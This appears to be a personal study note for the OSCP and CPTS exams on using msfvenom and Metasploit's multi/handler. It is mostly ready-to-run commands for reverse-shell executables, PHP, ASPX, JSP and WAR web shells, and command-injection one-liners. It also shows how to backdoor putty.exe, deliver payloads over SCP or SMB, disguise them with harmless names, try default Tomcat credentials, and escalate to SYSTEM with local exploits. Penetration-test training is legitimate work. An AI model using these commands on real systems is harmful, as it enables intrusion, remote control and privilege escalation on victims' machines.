# msfvenom - Payload Generation

> **Contents** [[#Core Syntax]] · [[#Flag Reference|Flags]] · [[#Staged vs Stageless — When to Choose|Staged vs stageless]] · [[#Discovery Commands]] · [[#Common Payloads by Platform|Payloads]] ([[#Windows]] · [[#Linux]] · [[#Web Shells]]) · [[#Encoding]] · [[#Catching the Connection — multi/handler|multi/handler]] · [[#Next — Privesc with a Local Exploit|Local exploit]] · [[#Format Quick Reference]] · [[#Exam Tips (OSCP / CPTS)|Exam Tips]]

## What is msfvenom?

msfvenom is a standalone command-line tool that generates payloads outside of msfconsole. Use it when there is no Metasploit exploit module for your situation and you need to create a payload file to deliver manually.

**msfconsole exploit** → Metasploit handles packaging and delivery automatically **msfvenom** → You generate the payload, deliver it yourself, catch the connection with `multi/handler`

> msfvenom replaced two older tools: `msfpayload` (generation) and `msfencode` (encoding). Both were merged into msfvenom in 2015. Ignore any tutorials referencing the old tools.

> **OSCP — plain shell or Meterpreter?**
> 
> |Payload|Catch with|Counts as your one Metasploit use?|
> |---|---|---|
> |`…/shell_reverse_tcp` (stageless **shell**)|`nc -lvnp <port>`|**No**: msfvenom + netcat is fine on any machine|
> |`…/meterpreter…` or any **staged** payload (`/shell/reverse_tcp`)|`multi/handler` only|**Yes**|
> 
> So for OSCP: default to **stageless `shell_reverse_tcp` + `nc`**. Meterpreter payloads are for your one Metasploit machine, and for CPTS (no limit).

---

## When to Use msfvenom

|Situation|Why msfvenom|
|---|---|
|File upload vulnerability — no Metasploit module|Generate a web shell or EXE, upload manually|
|SSH/FTP access to target|Transfer a payload binary, execute remotely|
|Need a Meterpreter session from a basic shell|Generate ELF/EXE, transfer and execute|
|Embedding payload in a legitimate binary|Inject into existing EXE with `-x`|
|Buffer overflow exploit — need raw shellcode|Generate with `-f c` or `-f raw`|
|Phishing delivery|Generate standalone EXE|

---

## Core Syntax

```
msfvenom -p <payload> LHOST=<your_ip> LPORT=<port> -f <format> -o <output_file>
```

```bash
# Concrete example — Windows Meterpreter reverse shell
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.14.1 LPORT=4444 -f exe -o shell.exe
```

---

## Flag Reference

|Flag|Purpose|Example|
|---|---|---|
|`-p`|Payload to use|`-p windows/x64/meterpreter_reverse_tcp`|
|`-f`|Output format|`-f exe`, `-f elf`, `-f raw`, `-f php`|
|`-o`|Output file (omit to print to stdout)|`-o shell.exe`|
|`-e`|Encoder|`-e x86/shikata_ga_nai`|
|`-i`|Encoding iterations|`-i 3`|
|`-b`|Bad characters to avoid|`-b '\x00\x0a\x0d'`|
|`-x`|Template binary (inject into existing file)|`-x putty.exe`|
|`-k`|Keep template's original behaviour when using `-x`|`-k`|
|`-a`|Override architecture|`-a x64`|
|`--platform`|Override platform|`--platform windows`|
|`-n`|Prepend NOP sled of N bytes|`-n 16`|
|`LHOST=`|Your listener IP (payload option, not a flag)|`LHOST=10.10.14.1`|
|`LPORT=`|Your listener port (payload option, not a flag)|`LPORT=4444`|

**Reading msfvenom's output:**

```
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload   ← fine, taken from -p
[-] No arch selected, selecting arch: x64 from the payload                              ← CHECK this matches the target
No encoder specified, outputting raw payload
Payload size: 74 bytes
Final size of elf file: 194 bytes                                                       ← file written
```

> **Architecture trap:** a payload name **without** `x64` is **32-bit**. `windows/shell_reverse_tcp` → `selecting arch: x86`. A 32-bit payload usually runs on 64-bit Windows, but 64-bit-only situations (exploits against 64-bit processes, some service binaries) need `windows/x64/…`. Check the target (`systeminfo`, `uname -m`) and say `x64` explicitly when it is.

> `-o shell.elf` and `> shell.elf` do the same thing (HTB uses `>`). `-o` avoids an empty file if the command fails.

> `LHOST` and `LPORT` are payload options, not flags — no `-` prefix. Check what a payload requires with `msfvenom -p <payload> --list-options`.

---

## Staged vs Stageless — When to Choose

||Staged (`/`)|Stageless (`_`)|
|---|---|---|
|**Size**|Small initial payload|Larger — full payload in one file|
|**Reliability**|Needs stable connection for second download|More reliable — single connection|
|**Use with**|msfconsole exploit modules|msfvenom standalone files|
|**Example**|`meterpreter/reverse_tcp`|`meterpreter_reverse_tcp`|

**Rule:** Generating a standalone file with msfvenom? **Use stageless** (underscore). Working inside msfconsole? Either works, staged is the default.

**Spotting it in the name:** each `/` after the platform/arch is a separate stage. `windows/meterpreter/reverse_tcp` = staged · `windows/meterpreter_reverse_tcp` = stageless. Not sure? `msfvenom -l payloads | grep <name>`: the description says `(staged)` or `(stageless)`.

**Choose staged when:**

- Buffer overflow with tight size constraint — staged minimises initial payload size
- Exploit module handles staging automatically (msfconsole default)

**Choose stageless when:**

- Generating a standalone file for manual delivery
- Intermittent or unreliable network connection — only needs to connect once
- Catching with `nc` instead of `multi/handler`

---

## Discovery Commands

```bash
# List all payloads (pipe through grep)
msfvenom -l payloads | grep windows | grep meterpreter
msfvenom -l payloads | grep linux | grep reverse

# List output formats
msfvenom -l formats

# List encoders
msfvenom -l encoders

# List platforms and architectures
msfvenom -l platforms
msfvenom -l archs

# Check what options a specific payload needs
msfvenom -p windows/x64/meterpreter/reverse_tcp --list-options
```

---

## Output Format Types

|Type|Formats|Use When|
|---|---|---|
|**Executable**|`exe`, `elf`, `macho`, `msi`, `apk`, `war`|You need a standalone file the target runs|
|**Transform**|`raw`, `c`, `python`, `powershell`, `csharp`, `hex`, `base64`|You need data to embed in an exploit, script, or loader|

**Rule:** Need a file the target runs → executable format. Need bytes to embed in something else → transform format.

---

## Common Payloads by Platform

### Windows

```bash
# Meterpreter reverse shell — EXE (stageless, most reliable for file delivery)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o shell.exe

# Basic command shell — EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o shell.exe

# PowerShell format (for command injection)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f powershell -o shell.ps1

# MSI installer (alternative delivery)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f msi -o shell.msi

# Raw shellcode for embedding in a C exploit
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f c
```

### Linux

```bash
# Plain shell — ELF, catch with nc (OSCP-safe)
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ip> LPORT=443 -f elf -o shell.elf
#   attacker: sudo nc -lvnp 443  ·  target: chmod +x shell.elf && ./shell.elf

# Meterpreter reverse shell — ELF
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f elf -o shell.elf
# After transfer: chmod +x shell.elf && ./shell.elf

# Basic shell — ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f elf -o shell.elf
```

### Web Shells

```bash
# PHP (WordPress, Joomla, custom PHP apps)
msfvenom -p php/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f raw -o shell.php
# Check the file starts with <?php — remove comment markers if needed

# ASPX (Windows IIS / .NET) — clue: aspnet_client folder in the web root / FTP root
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f aspx -o shell.aspx
# OSCP-safe ASPX: plain shell, catch with nc
msfvenom -p windows/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f aspx -o shell.aspx
# Trigger: browse to http://<target>/shell.aspx → BLANK page = normal, check your listener

# JSP (Java web servers)
msfvenom -p java/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f jsp -o shell.jsp

# WAR (Tomcat, JBoss, GlassFish — deploy via Manager interface)
msfvenom -p java/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f war -o shell.war
```

### Command Injection Payloads (No File Needed)

```bash
# Python one-liner — paste directly into command execution
msfvenom -p cmd/unix/reverse_python LHOST=<ip> LPORT=4444 -f raw
# Output: python -c "exec(...)" — paste into vulnerable input

# Bash one-liner
msfvenom -p cmd/unix/reverse_bash LHOST=<ip> LPORT=4444 -f raw
```

### Other Platforms

```bash
# macOS
msfvenom -p osx/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f macho -o shell.macho

# Android APK
msfvenom -p android/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -o evil.apk
```

---

## Template Injection (Disguise Payload as Legitimate Binary)

Inject a payload into an existing executable — the file appears to be (and may still function as) the original application.

```bash
# Inject into putty.exe
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 \
  -x /path/to/putty.exe -f exe -o putty_backdoor.exe

# -k flag: keep original application behaviour (runs payload in separate thread)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 \
  -x /path/to/putty.exe -k -f exe -o putty_backdoor.exe
```

**Detection risks:**

- File hash changes — integrity checking will flag it
- Digital signature becomes invalid — Windows shows "publisher could not be verified"
- AV heuristics detect legitimate binaries with injected code sections

> Useful in labs and CTFs. In real defended environments, needs additional obfuscation.

---

## Encoding

Encoding transforms payload bytes to remove bad characters or change byte patterns.

```bash
# Encode with shikata_ga_nai (3 iterations)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 \
  -f exe -e x86/shikata_ga_nai -i 3 -o encoded.exe

# Remove specific bad characters (msfvenom auto-selects encoder)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 \
  -f c -b '\x00\x0a\x0d'
```

### Encoding ≠ AV Bypass

**The common misconception:** Encoding bypasses antivirus. **The reality:** It does not work against modern AV/EDR.

Modern defences use:

- **Heuristic analysis** — examines what code does, not just what it looks like
- **Sandboxing** — executes the file, watches behaviour
- **AMSI** — intercepts scripts after decoding but before execution
- **ML models** — detect malicious patterns even in polymorphic code

The shikata_ga_nai decoder stub itself is a known signature. Encoding with 10 iterations will still be caught by virtually every modern endpoint product.

**Encoding IS useful for:**

- **Bad character removal** in buffer overflow exploits where certain bytes break the delivery channel
- **Format compliance** when a delivery channel has character set restrictions

> If you need real AV evasion, look beyond msfvenom — custom loaders, process injection, AMSI bypass, and payload obfuscation tools are the path forward. Not needed for OSCP or CPTS.

---

## Catching the Connection — multi/handler

`exploit/multi/handler` is Metasploit's universal listener. It works with every payload type — Meterpreter, command shells, PHP, Python, and more.

### Basic Setup

```bash
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter_reverse_tcp   # must match msfvenom -p exactly
set LHOST <your_ip>
set LPORT 4444
show options                                       # verify before running
run
# Waiting... when payload executes on target, session opens automatically
```

### The Golden Rule — Everything Must Match

The most common reason a handler fails to catch a shell is a mismatch. Three values must be **identical** between msfvenom and multi/handler:

|Parameter|In msfvenom|In multi/handler|
|---|---|---|
|Payload|`-p windows/x64/meterpreter_reverse_tcp`|`set PAYLOAD windows/x64/meterpreter_reverse_tcp`|
|LHOST|`LHOST=10.10.14.1`|`set LHOST 10.10.14.1`|
|LPORT|`LPORT=4444`|`set LPORT 4444`|

If any differ, the connection arrives but nothing happens — no error, just silence. The most common mistake is generating stageless (`_`) but setting handler to staged (`/`) or vice versa.

### Useful Handler Options

```bash
# Run handler as background job — keeps msfconsole prompt free while waiting
run -j
# When a session opens you'll see a notification — interact with: sessions -i <id>

# Keep listening after first session (for multiple targets with same payload)
set ExitOnSession false
run -j

# Auto-run a post module immediately when any session opens
set AutoRunScript post/windows/manage/migrate
# Useful when deploying same payload to multiple hosts — consistent setup automatically
```

### Full Workflow — Generate → Deliver → Catch

```bash
# Terminal 1 — generate payload
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<your_ip> LPORT=4444 -f exe -o shell.exe

# Terminal 2 — start handler BEFORE delivering payload
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter_reverse_tcp
set LHOST <your_ip>
set LPORT 4444
run -j

# Terminal 1 — deliver payload (method depends on your access)
# Via SCP if you have SSH creds:
scp shell.exe user@<target>:/tmp/shell.exe
# Via SMB:
smbclient //<target>/share -N -c "put shell.exe"
# Via web upload — use browser or curl

# On target — execute (or wait for victim to run it)
# Linux:
chmod +x shell.exe && ./shell.exe
# Windows cmd:
shell.exe

# Back in msfconsole — session appears automatically
# [*] Meterpreter session 1 opened
sessions -i 1
meterpreter >
```

### Next — Privesc with a Local Exploit

Web shells land as a low-privilege service user (`IIS APPPOOL\Web`, `www-data`). Use the session for a local exploit:

```bash
# ── ATTACKER MACHINE (msfconsole) ─────────────────────────────
# 1. Check who/what you are, then park the session
getuid                                     # IIS APPPOOL\Web → low priv
sysinfo                                    # note x86 / x64
background
# 2. List candidate local exploits
use post/multi/recon/local_exploit_suggester
set SESSION 1
run
# 3. Try the hits top-down, e.g.:
use exploit/windows/local/ms10_015_kitrap0d
set SESSION 1
set LHOST tun0
# NEW port: your first handler may still hold 4444
set LPORT 4445
run
# 4. New session opens
getuid                                     # NT AUTHORITY\SYSTEM
```

> **Not every hit works.** Checks aren't 100% accurate. Move down the list when one fails. `bypassuac_*` hits fail for service accounts: UAC bypass needs a user who is already a local admin. **OSCP:** handler + suggester + local exploit all count as your one Metasploit machine. More on reading the suggester output → [[metasploit_post]] (Local exploit through an existing session).

> **Session opens then dies right away** (`Reason: Died`)? Common for web shells: the web server process (IIS app pool, `w3wp.exe`) kills or recycles it. Set `set AutoRunScript post/windows/manage/migrate` on the handler so it moves into another process on arrival, then trigger again. Also check the arch (x86 vs x64) and staged vs stageless match.

> **Start the handler before executing the payload** — if the payload connects back before your handler is listening, the connection is dropped and you'll need to re-execute the payload.

---

## Format Quick Reference

|Scenario|Payload|Format|
|---|---|---|
|Windows file drop|`windows/x64/meterpreter_reverse_tcp`|`-f exe`|
|Linux SSH transfer|`linux/x64/meterpreter_reverse_tcp`|`-f elf`|
|PHP file upload|`php/meterpreter_reverse_tcp`|`-f raw`|
|IIS/ASPX upload|`windows/x64/meterpreter_reverse_tcp`|`-f aspx`|
|Tomcat deploy|`java/meterpreter/reverse_tcp`|`-f war`|
|JSP upload|`java/meterpreter/reverse_tcp`|`-f jsp`|
|Python command injection|`cmd/unix/reverse_python`|`-f raw`|
|C exploit shellcode|any|`-f c`|
|PowerShell execution|`windows/x64/meterpreter_reverse_tcp`|`-f powershell`|
|macOS|`osx/x64/meterpreter_reverse_tcp`|`-f macho`|
|Android|`android/meterpreter/reverse_tcp`|(auto)|

---

## Exam Tips (OSCP / CPTS)

- **OSCP: stageless `shell_reverse_tcp` + `nc` on every machine.** Meterpreter payloads and `multi/handler` count as your one Metasploit machine.
- **CPTS:** no limit, Meterpreter + `multi/handler` is fine everywhere.
- **Delivering the file:** upload (web, FTP, SMB, `scp`) → make it executable (`chmod +x` on Linux) → run it (browse to it, command injection, cron, service). Name it something harmless-looking (`backup.elf`, `update.exe`). A raw msfvenom `.exe` is caught by Windows Defender almost every time: see [[shells]] (Defender) for options.
- **Writable FTP + web server on the same root = upload a shell, browse to it.** `aspnet_client` → `.aspx` · PHP app → `.php`. Full flow → [[metasploit_enumeration]] (FTP + IIS).
- **Stageless for standalone files** — when generating a file with msfvenom for manual delivery, always use the underscore (`_`) variant. Staged payloads need a reliable second connection to download the stage; standalone files don't always get one.
- **PHP shell — check the opening tag** — msfvenom sometimes outputs `/*<?php /**/` as the opening. If the web server doesn't execute it, open the file and fix it to `<?php`.
- **`--list-options` before generating** — confirm which options a payload requires before running the full command.
- **`chmod +x` on Linux ELF files** — always required before executing. Transfer doesn't preserve execute permission.
- **WAR files for Tomcat** — if you find a Tomcat Manager interface, try default creds (`admin:admin`, `tomcat:tomcat`, `admin:s3cr3t`). If you get in, deploy a WAR shell directly through the UI.
- **multi/handler payload must match exactly** — if the connection arrives but drops immediately, the payload type in your handler doesn't match what msfvenom generated. Check staged vs stageless (`/` vs `_`).
- **Encoding for bad characters only** — don't encode payloads hoping to bypass AV. Use encoding only when a specific bad character is causing your exploit to break.